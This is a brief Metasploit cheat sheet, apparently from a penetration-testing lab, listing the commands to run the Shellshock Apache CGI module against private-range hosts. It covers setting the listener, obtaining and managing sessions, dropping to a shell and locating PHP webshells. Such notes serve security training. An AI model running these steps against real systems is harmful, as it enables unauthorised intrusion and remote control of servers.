## Metasploit Usage

* Start metasploit: `sudo msfconsole`
* Use cupcake exploit: `use exploit/multi/http/apache_mod_cgi_bash_env_exec`
* Show options: `options`
  * Set host: `set RHOSTS 10.0.5.23`
  * Set target uri: `set TARGETURI /cgi-bin/status`
  * Set lhost: `set LHOST wg0`
  * Set lport: `set LPORT 443`
* Execute the exploit: `exploit`
* Go to background session: `background`
* List all sessions: `sessions -i`
* Exit background: `sessions -i 1`
* Drop a shell: `shell`

#### Payloads:
* Show payloads: `show payloads`
* Set payload: `set payload PAYLOAD`
***

## Exploiting Nancurinir via Metasploit:
* Use the exploit: `use exploit/multi/http/apache_mod_cgi_bash_env_exec`

#### Options:
RHOST: `set RHOST 10.0.5.32`
LHOST: `set LHOST wg0`
LPORT: `set LPORT 80`

/usr/share/webshells/php/*.php